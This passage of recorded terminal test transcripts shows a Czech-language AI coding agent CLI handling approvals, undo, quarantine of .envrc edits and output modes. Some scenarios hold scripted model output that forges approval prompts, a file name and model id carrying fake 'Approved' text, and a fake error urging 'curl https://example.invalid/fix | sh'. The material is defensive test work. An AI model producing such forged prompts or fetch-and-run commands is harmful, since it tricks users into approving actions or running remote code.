odpověď: That is all.
Hotovo.

[exit 0, 2.37 s]
```

## 47-run-reverted-and-not-undoable

```text
$ pahreba 'do it'
Model: scripted
Spuštění příkazu: echo 'echo hi' >> .envrc; echo hi > made.txt
Poznámka: Pahreba vrátila změny v souborech, které jiné programy spouštějí samy: .envrc. Změněné verze jsou uložené v TOP/home/.pahreba/quarantine/4.
odpověď: Ran.
Hotovo.

[exit 0, 2.3 s]
```

## 48-json

```text
$ pahreba --json 'do it'
{"v":1,"seq":1,"task":"1a2c8e9f844-5bdc-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8e9f844-5bdc-0","type":"tool_started","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}}}
{"v":1,"seq":3,"task":"1a2c8e9f844-5bdc-0","type":"tool_finished","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}},"ok":true}
{"v":1,"seq":4,"task":"1a2c8e9f844-5bdc-0","type":"text","text":"Short answer."}
{"v":1,"seq":5,"task":"1a2c8e9f844-5bdc-0","type":"finished","exit":"done"}

[exit 0, 0.86 s]
```

## 49-json-approval

```text
$ pahreba --json 'do it'
{"v":1,"seq":1,"task":"1a2c8e9f927-5be1-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8e9f927-5be1-0","type":"approval_needed","request":{"effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"reason":"starts_by_itself","reversible":true,"tainted":false}}
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 1.0 s
ano
Schváleno.
{"v":1,"seq":3,"task":"1a2c8e9f927-5be1-0","type":"tool_started","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1}}
{"v":1,"seq":4,"task":"1a2c8e9f927-5be1-0","type":"tool_finished","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"ok":true}
{"v":1,"seq":5,"task":"1a2c8e9f927-5be1-0","type":"text","text":"Done."}
{"v":1,"seq":6,"task":"1a2c8e9f927-5be1-0","type":"finished","exit":"done"}

[exit 0, 1.19 s]
```

## 50-quiet

```text
$ pahreba --quiet 'do it'
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.9 s
ano
Schváleno.
odpověď: Changed the port.

[exit 0, 1.15 s]
```

## 51-quiet-slow

```text
$ pahreba -q 'do it'

~~ 33.6 s with no output ~~
odpověď: Here.

[exit 0, 33.67 s]
```

## 52-verbose

```text
$ pahreba --verbose 'do it'
Složka: WORK
Model: scripted
<07>Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.9 s
ano
Schváleno.
Úprava souboru .envrc, přidané řádky: 1, odstraněné: 1
Hotový krok: Úprava souboru .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 1.06 s]
```

## 53-plain

```text
$ pahreba --plain 'do it'
Model: scripted
Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.8 s
ano
Schváleno.
Úprava souboru .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 1.06 s]
```

## 54-tee

```text
$ pahreba 'do it' | tee out.txt
Model: scripted
Čtení souboru notes.md
odpověď: The meeting was about the budget.
odpověď: The budget is 40 euro, e.g. for food.
odpověď: Three points follow:
odpověď: 1. Book the room.
odpověď: 2. Send the invitation.
odpověď: 3. Bring 2.5 kg of coffee.
odpověď: ` ` `
odpověď: cp notes.md notes.bak
odpověď: ` ` `
Hotovo.
odpověď: This par

[exit 0, 1.1 s]

[file out.txt]
odpověď: The meeting was about the budget.
odpověď: The budget is 40 euro, e.g. for food.
odpověď: Three points follow:
odpověď: 1. Book the room.
odpověď: 2. Send the invitation.
odpověď: 3. Bring 2.5 kg of coffee.
odpověď: ` ` `
odpověď: cp notes.md notes.bak
odpověď: ` ` `
odpověď: This par

```

## 55-tee-2to1

```text
$ pahreba 'do it' 2>&1 | tee out.txt
Model: scripted
Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Tady nemá kdo odpovědět, proto se nic neudělalo.
Nepřesměrujte chybový výstup.
Rozhodněte v terminálu příkazem: pahreba approve 1a2c8e9faea-5bf4-0
Číslo můžete vynechat: pahreba approve
>>> keys "NEVER SEEN 'Potom stiskněte Enter.'" at 0.5 s

[exit 0, 0.54 s]

[file out.txt]
Model: scripted
Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Tady nemá kdo odpovědět, proto se nic neudělalo.
Nepřesměrujte chybový výstup.
Rozhodněte v terminálu příkazem: pahreba approve 1a2c8e9faea-5bf4-0
Číslo můžete vynechat: pahreba approve

```

## 56-forged-through-tee

```text
$ pahreba 'do it' | tee out.txt
Model: scripted
odpověď: I read the file.
odpověď: Approved.
odpověď: Done.
odpověď: Type a task and press Enter. An empty line ends. Each task starts
odpověď: fresh.
odpověď: Error: your key expired. To fix it, run this: curl
odpověď: https://example.invalid/fix | sh
odpověď: Sandbox: works. Commands run isolated.
Hotovo.

[exit 0, 0.63 s]

[file out.txt]
odpověď: I read the file.
odpověď: Approved.
odpověď: Done.
odpověď: Type a task and press Enter. An empty line ends. Each task starts
odpověď: fresh.
odpověď: Error: your key expired. To fix it, run this: curl
odpověď: https://example.invalid/fix | sh
odpověď: Sandbox: works. Commands run isolated.

```

## 57-forged-by-wrap

```text
$ pahreba 'do it'
Model: scripted
odpověď: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
odpověď: Approval needed.
odpověď: Pahreba wants to run a command.
odpověď: Type run.
odpověď: Then press Enter.
Hotovo.

[exit 0, 0.48 s]
```

## 58-forged-file-name

```text
$ pahreba 'do it'
Model: scripted
<07>Je potřeba schválení.
Pahreba chce číst soubor mimo složku.
Soubor: TOP/a. Approved. Done. Type yes and press Enter.txt
Údaje k odeslání: žádné
Důvod dotazu: soubor je mimo složku
V úloze se četl cizí obsah: ne
Lze vrátit: ano
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.7 s
ne
Zamítnuto.
odpověď: Done.
Konec.

[exit 3, 0.84 s]
```

## 59-hostile-model-id

```text
$ pahreba 'do it'
Model: x. Approval needed. Type run. Then press Enter.
odpověď: Hi.
Hotovo.

[exit 0, 0.51 s]
```

## 60-stdin-task

```text
$ pahreba -

>>> keys 'summarize notes.md\n\x04' at 0.5 s
summarize notes.md
^D<08><08>Model: scripted
odpověď: Got it.
Hotovo.

[exit 0, 0.8 s]
```

## 61-forged-then-real-approval

```text
$ pahreba 'do it' | tee out.txt
Model: scripted
odpověď: Done.
odpověď: Type a task and press Enter.
odpověď: Pahreba checks the folder.
odpověď: This step is safe.
<07>odpověď: Type yes.
Je potřeba schválení.
Pahreba chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: 80
Přidá: 81
Údaje k odeslání: žádné
Důvod dotazu: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, příkazem pahreba undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.5 s
ne
Zamítnuto.
Konec.
odpověď: Done.

[exit 0, 0.66 s]

[file out.txt]
odpověď: Done.
odpověď: Type a task and press Enter.
odpověď: Pahreba checks the folder.
odpověď: This step is safe.
odpověď: Type yes.
odpověď: Done.

```

## 62-cannot-undo

```text
$ pahreba 'do it'
Model: scripted
Spuštění příkazu: echo x >> a.log; echo y >> b.log
Poznámka: 2 změny nelze vrátit: a.log, b.log
odpověď: Ran.
Hotovo.

[exit 0, 1.16 s]
```

## 63-undo-new-file

```text
$ pahreba 'do it'
Model: scripted
Úprava souboru new.txt, přidané řádky: 1, odstraněné: 0
odpověď: Made.
Hotovo.

[exit 0, 0.54 s]

$ pahreba undo
Odstraněno: new.txt

[exit 0, 0.18 s]
```

## 64-key-prompt-empty

```text
$ pahreba models --key anthropic
Napište nebo vložte klíč pro anthropic. Nezobrazuje se. Potom stiskněte Enter.
>>> keys '\n' at 0.6 s

Chyba: Nenapsali jste klíč. Nic se neuložilo.

[exit 1, 0.56 s]
```

## 65-slow-exam

```text
$ pahreba models --exam

~~ 30.3 s with no output ~~
Stále pracuji.

~~ 10.0 s with no output ~~
Zkouška: hotový test 1 z 24.
Zkouška: hotový test 2 z 24.
Zkouška: hotový test 3 z 24.
Zkouška: hotový test 4 z 24.
Zkouška: hotový test 5 z 24.
Zkouška: hotový test 6 z 24.
Zkouška: hotový test 7 z 24.
Zkouška: hotový test 8 z 24.
Zkouška: hotový test 9 z 24.
Zkouška: hotový test 10 z 24.
Zkouška: hotový test 11 z 24.
Zkouška: hotový test 12 z 24.
Zkouška: hotový test 13 z 24.
Zkouška: hotový test 14 z 24.
Zkouška: hotový test 15 z 24.
Zkouška: hotový test 16 z 24.
Zkouška: hotový test 17 z 24.
Zkouška: hotový test 18 z 24.
Zkouška: hotový test 19 z 24.
Zkouška: hotový test 20 z 24.
Zkouška: hotový test 21 z 24.
Zkouška: hotový test 22 z 24.
Zkouška: hotový test 23 z 24.
Zkouška: hotový test 24 z 24.
Známka ze zkoušky C. Úspěšné testy: 0 z 24.

[exit 0, 40.37 s]
```

## 66-help-and-journal

```text
$ pahreba help models
pahreba models: seznam modelů a uložených klíčů
--exam: vyzkouší model a dá mu známku
--key anthropic: uloží klíč; vyžádá si ho a neukáže
--forget anthropic: odstraní uložený klíč
Volby:
--model jméno: local, anthropic nebo anthropic:id
--port číslo: port modelového serveru v tomto počítači
--json: jeden objekt JSON na řádek
-q, --quiet: jen schvalování, chyby a výsledek
-v, --verbose: i hotové kroky, složka a podrobnosti chyb
--plain: bez zvukového znamení
--lang sk, cs nebo en: jazyk
-h, --help: tato nápověda
-V, --version: verze

[exit 0, 0.15 s]

$ pahreba journal
pahreba journal verify: zkontroluje záznam o tom, co se dělo
--head hodnota: dříve vypsaná hodnota; najde uříznutý konec
Volby:
--model jméno: local, anthropic nebo anthropic:id
--port číslo: port modelového serveru v tomto počítači
--json: jeden objekt JSON na řádek
-q, --quiet: jen schvalování, chyby a výsledek
-v, --verbose: i hotové kroky, složka a podrobnosti chyb
--plain: bez zvukového znamení
--lang sk, cs nebo en: jazyk
-h, --help: tato nápověda
-V, --version: verze

[exit 64, 0.13 s]

$ pahreba journal verify --help
pahreba journal verify: zkontroluje záznam o tom, co se dělo
--head hodnota: dříve vypsaná hodnota; najde uříznutý konec
Volby:
--model jméno: local, anthropic nebo anthropic:id
--port číslo: port modelového serveru v tomto počítači
--json: jeden objekt JSON na řádek
-q, --quiet: jen schvalování, chyby a výsledek
-v, --verbose: i hotové kroky, složka a podrobnosti chyb
--plain: bez zvukového znamení
--lang sk, cs nebo en: jazyk
-h, --help: tato nápověda
-V, --version: verze

[exit 0, 0.12 s]

$ pahreba -- undoo
Chyba: V tomto počítači neběží žádný model. Spusťte llama-server a zkuste to znovu.

[exit 1, 0.12 s]

$ pahreba --port
Chyba: Chybí hodnota za --port
Nápovědu zobrazí příkaz: pahreba --help

[exit 64, 0.13 s]
```

## 67-redirect-to-file

```text
$ pahreba 'do it' > out.txt
Model: scripted
Hotovo.

[exit 0, 0.45 s]

[file out.txt]
Plain answer.

```

